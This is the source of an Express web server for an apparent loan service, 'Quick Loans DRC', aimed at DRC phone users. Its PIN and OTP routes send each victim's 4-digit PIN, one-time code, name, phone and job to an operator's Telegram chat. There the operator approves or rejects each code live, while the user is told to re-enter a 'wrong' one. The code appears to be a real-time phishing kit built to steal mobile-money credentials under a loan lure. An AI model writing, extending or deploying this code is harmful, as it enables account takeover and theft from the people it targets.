const express = require("express");
const path = require("path");
const crypto = require("crypto");

const app = express();
const PORT = process.env.PORT || 3000;

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "";
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || "";

const MONTHLY_RATE = 0.045;
const ALLOWED_TYPES = ["school", "emergency", "personal", "business"];
const ALLOWED_TERMS = [2, 4, 6, 8, 10, 12, 14, 16, 18];
const ALLOWED_CURRENCIES = ["USD", "CDF"];

const applications = [];
const sessions = new Map();

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

app.get("/health", (_req, res) => {
  res.json({ ok: true });
});

function calculateLoan(principal, term) {
  const principalPart = principal / term;
  let remaining = principal;
  let rawInterest = 0;

  for (let m = 0; m < term; m += 1) {
    rawInterest += remaining * MONTHLY_RATE;
    remaining -= principalPart;
  }

  const interest = Number(rawInterest.toFixed(2));
  const total = Number((principal + interest).toFixed(2));
  const firstMonthly = Number((principalPart + principal * MONTHLY_RATE).toFixed(2));
  const lastMonthly = Number((principalPart + principalPart * MONTHLY_RATE).toFixed(2));
  const monthlyInstallment = firstMonthly;

  return { interest, total, firstMonthly, lastMonthly, monthlyInstallment };
}

function validateBasePayload(body) {
  const {
    lang,
    loanType,
    currency,
    amount,
    months,
    fullName,
    city,
    occupation,
    phone,
  } = body || {};

  const principal = Number(amount);
  const term = Number(months);
  const cleanPhone = String(phone || "").replace(/\s+/g, "");

  if (!ALLOWED_TYPES.includes(loanType)) {
    return { error: "Invalid loan type." };
  }
  if (!ALLOWED_CURRENCIES.includes(currency)) {
    return { error: "Invalid currency." };
  }
  if (!Number.isFinite(principal) || principal <= 0) {
    return { error: "Enter a valid amount." };
  }
  if (!ALLOWED_TERMS.includes(term)) {
    return { error: "Choose 2, 4, 6, 8, 10, 12, 14, 16, or 18 months." };
  }
  if (!fullName || String(fullName).trim().length < 2) {
    return { error: "Enter your full name." };
  }
  if (!occupation || String(occupation).trim().length < 2) {
    return { error: "Enter your job or occupation." };
  }
  if (!/^\+?243\d{9}$/.test(cleanPhone)) {
    return { error: "Use a DRC phone number like +243970000000." };
  }

  const calc = calculateLoan(principal, term);

  return {
    data: {
      lang: ["en", "fr", "ln"].includes(lang) ? lang : "fr",
      loanType,
      currency,
      amount: principal,
      months: term,
      monthlyRate: MONTHLY_RATE,
      ...calc,
      fullName: String(fullName).trim(),
      city: String(city || "Kinshasa").trim(),
      occupation: String(occupation).trim(),
      phone: cleanPhone.startsWith("+") ? cleanPhone : `+${cleanPhone}`,
    },
  };
}

function createGate() {
  return {
    decision: "pending",
    attempt: 0,
    lastPromptedAttempt: 0,
    lastValue: "",
  };
}

function resetGateForRetry(gate) {
  gate.decision = "pending";
  gate.lastPromptedAttempt = 0;
}

async function sendTelegramGatePrompt(sessionId, stageName, payload, valueLabel, valueText, gate) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID || typeof fetch !== "function") {
    return;
  }

  const text = [
    `Quick Loans DRC - ${stageName}`,
    `Session: ${sessionId}`,
    `Name: ${payload.fullName}`,
    `City: ${payload.city}`,
    `Job: ${payload.occupation}`,
    `Phone: ${payload.phone}`,
    `${valueLabel}: ${valueText || "—"}`,
    `Loan: ${payload.loanType} · ${payload.amount} ${payload.currency} · ${payload.months} mo`,
    `Interest: ${payload.interest} ${payload.currency} · Total: ${payload.total} ${payload.currency}`,
  ].join("\n");

  await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: TELEGRAM_CHAT_ID,
      text,
      reply_markup: {
        inline_keyboard: [
          [
            { text: "Accept", callback_data: `accept:${sessionId}:${gate.attempt}` },
            { text: "Reject", callback_data: `reject:${sessionId}:${gate.attempt}` },
          ],
        ],
      },
    }),
  });
}

async function answerTelegramCallback(callbackQueryId, text) {
  if (!TELEGRAM_BOT_TOKEN || typeof fetch !== "function") {
    return;
  }
  await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      callback_query_id: callbackQueryId,
      text,
    }),
  });
}

function resolveGateFromParts(action, sessionId, attemptStr) {
  const session = sessions.get(String(sessionId));
  if (!session) {
    return { ok: false, reason: "Session not found" };
  }
  const activeGate =
    session.pinGate.decision === "pending" && session.pinGate.attempt > 0
      ? session.pinGate
      : session.otpGate.decision === "pending" && session.otpGate.attempt > 0
      ? session.otpGate
      : session.otpGate.attempt > 0
      ? session.otpGate
      : session.pinGate;

  const targetAttempt = Number(attemptStr);
  if (Number.isFinite(targetAttempt) && targetAttempt > 0) {
    const matchedGate =
      session.pinGate.attempt === targetAttempt
        ? session.pinGate
        : session.otpGate.attempt === targetAttempt
        ? session.otpGate
        : activeGate;

    if (action === "accept") {
      matchedGate.decision = "accepted";
      return { ok: true, reason: "Accepted" };
    }
    if (action === "reject") {
      matchedGate.decision = "rejected";
      return { ok: true, reason: "Rejected" };
    }
    return { ok: false, reason: "Unknown action" };
  }

  if (action === "accept") {
    activeGate.decision = "accepted";
    return { ok: true, reason: "Accepted" };
  }
  if (action === "reject") {
    activeGate.decision = "rejected";
    return { ok: true, reason: "Rejected" };
  }
  return { ok: false, reason: "Unknown action" };
}

app.post("/api/telegram/webhook", async (req, res) => {
  const cq = req.body && req.body.callback_query;
  if (cq && typeof cq.data === "string") {
    const [action, sessionId, attemptStr] = cq.data.split(":");
    const result = resolveGateFromParts(action, sessionId, attemptStr);
    await answerTelegramCallback(cq.id, result.reason);
  }
  res.json({ ok: true });
});

app.post("/api/telegram/decision", (req, res) => {
  const { sessionId, otpId, action, attempt } = req.body || {};
  const id = sessionId || otpId;
  const result = resolveGateFromParts(action, id, attempt);
  if (!result.ok) {
    return res.status(400).json({ error: result.reason });
  }
  res.json({ ok: true, sessionId: id, decision: action });
});

app.post("/api/session/start", (req, res) => {
  const parsed = validateBasePayload(req.body);
  if (parsed.error) {
    return res.status(400).json({ error: parsed.error });
  }

  const sessionId = crypto.randomBytes(6).toString("hex");
  const expiresAt = Date.now() + 15 * 60 * 1000;

  sessions.set(sessionId, {
    expiresAt,
    payload: parsed.data,
    pinGate: createGate(),
    otpGate: createGate(),
  });

  res.status(201).json({
    sessionId,
    phone: parsed.data.phone,
    expiresInSeconds: 900,
  });
});

app.post("/api/session/pin", async (req, res) => {
  const { sessionId, pin, resend } = req.body || {};
  const session = sessions.get(String(sessionId));
  if (!session) {
    return res.status(400).json({ error: "Session not found. Restart." });
  }
  if (Date.now() > session.expiresAt) {
    sessions.delete(String(sessionId));
    return res.status(400).json({ error: "Session expired. Restart." });
  }

  const cleanPin = String(pin || "").trim();
  if (!/^\d{4}$/.test(cleanPin)) {
    return res.status(400).json({ error: "Enter a 4-digit PIN." });
  }

  const gate = session.pinGate;

  if (resend) {
    resetGateForRetry(gate);
    gate.attempt += 1;
    gate.lastValue = cleanPin;
    gate.lastPromptedAttempt = gate.attempt;
    if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      await sendTelegramGatePrompt(
        String(sessionId),
        "Phone & PIN Confirmation (Resent)",
        session.payload,
        "PIN",
        cleanPin,
        gate
      );
    }
    return res.status(202).json({
      status: "pending",
      stage: "pin",
      sessionId: String(sessionId),
    });
  }

  if (gate.lastValue !== cleanPin && gate.attempt > 0) {
    resetGateForRetry(gate);
  }

  if (gate.attempt === 0 || (gate.decision === "pending" && gate.lastValue !== cleanPin)) {
    gate.attempt += 1;
    gate.decision = "pending";
  }
  gate.lastValue = cleanPin;

  if (gate.decision === "pending" && TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    if (gate.lastPromptedAttempt !== gate.attempt) {
      gate.lastPromptedAttempt = gate.attempt;
      await sendTelegramGatePrompt(
        String(sessionId),
        "Phone & PIN Confirmation",
        session.payload,
        "PIN",
        cleanPin,
        gate
      );
    }
    return res.status(202).json({
      status: "pending",
      stage: "pin",
      sessionId: String(sessionId),
    });
  }

  if (gate.decision === "rejected") {
    return res.status(409).json({
      status: "rejected",
      error: "Wrong code, please re enter correct pin.",
    });
  }

  session.payload.pin = "****";
  return res.status(200).json({
    status: "accepted",
    stage: "pin",
    sessionId: String(sessionId),
    phone: session.payload.phone,
  });
});

app.post("/api/session/otp/send", async (req, res) => {
  const { sessionId, resend } = req.body || {};
  const session = sessions.get(String(sessionId));
  if (!session) {
    return res.status(400).json({ error: "Session not found. Restart." });
  }
  if (Date.now() > session.expiresAt) {
    sessions.delete(String(sessionId));
    return res.status(400).json({ error: "Session expired. Restart." });
  }

  const gate = session.otpGate;
  if (resend && gate.attempt > 0) {
    resetGateForRetry(gate);
    gate.attempt += 1;
    gate.lastPromptedAttempt = gate.attempt;
    if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      await sendTelegramGatePrompt(
        String(sessionId),
        "Verification OTP (Resent)",
        session.payload,
        "OTP Entered",
        gate.lastValue || "—",
        gate
      );
    }
  }

  res.status(201).json({
    sessionId: String(sessionId),
    phone: session.payload.phone,
  });
});

app.post("/api/applications", async (req, res) => {
  const { sessionId, otp, resend } = req.body || {};
  const session = sessions.get(String(sessionId));
  if (!session) {
    return res.status(400).json({ error: "Session not found. Restart." });
  }
  if (Date.now() > session.expiresAt) {
    sessions.delete(String(sessionId));
    return res.status(400).json({ error: "Session expired. Restart." });
  }

  const cleanOtp = String(otp || "").trim();
  if (!/^\d{4}$/.test(cleanOtp)) {
    return res.status(400).json({ error: "Enter a 4-digit verification code." });
  }

  const gate = session.otpGate;

  if (resend) {
    resetGateForRetry(gate);
    gate.attempt += 1;
    gate.lastValue = cleanOtp;
    gate.lastPromptedAttempt = gate.attempt;
    if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      await sendTelegramGatePrompt(
        String(sessionId),
        "Verification OTP (Resent)",
        session.payload,
        "OTP Entered",
        cleanOtp,
        gate
      );
    }
    return res.status(202).json({
      status: "pending",
      stage: "otp",
      sessionId: String(sessionId),
    });
  }

  if (gate.lastValue !== cleanOtp && gate.attempt > 0) {
    resetGateForRetry(gate);
  }

  if (gate.attempt === 0 || (gate.decision === "pending" && gate.lastValue !== cleanOtp)) {
    gate.attempt += 1;
    gate.decision = "pending";
  }
  gate.lastValue = cleanOtp;

  if (gate.decision === "pending" && TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    if (gate.lastPromptedAttempt !== gate.attempt) {
      gate.lastPromptedAttempt = gate.attempt;
      await sendTelegramGatePrompt(
        String(sessionId),
        "Verification OTP",
        session.payload,
        "OTP Entered",
        cleanOtp,
        gate
      );
    }
    return res.status(202).json({
      status: "pending",
      stage: "otp",
      sessionId: String(sessionId),
    });
  }

  if (gate.decision === "rejected") {
    return res.status(409).json({
      status: "rejected",
      error: "Wrong code, please re enter correct pin.",
    });
  }

  sessions.delete(String(sessionId));
  const reference = `QLD-${crypto.randomBytes(3).toString("hex").toUpperCase()}`;
  const record = {
    reference,
    ...session.payload,
    otpEntered: cleanOtp,
    status: "submitted",
    createdAt: new Date().toISOString(),
  };

  applications.push(record);
  res.status(201).json(record);
});

app.listen(PORT, () => {
  console.log(`Quick Loans DRC running on port ${PORT}`);
});
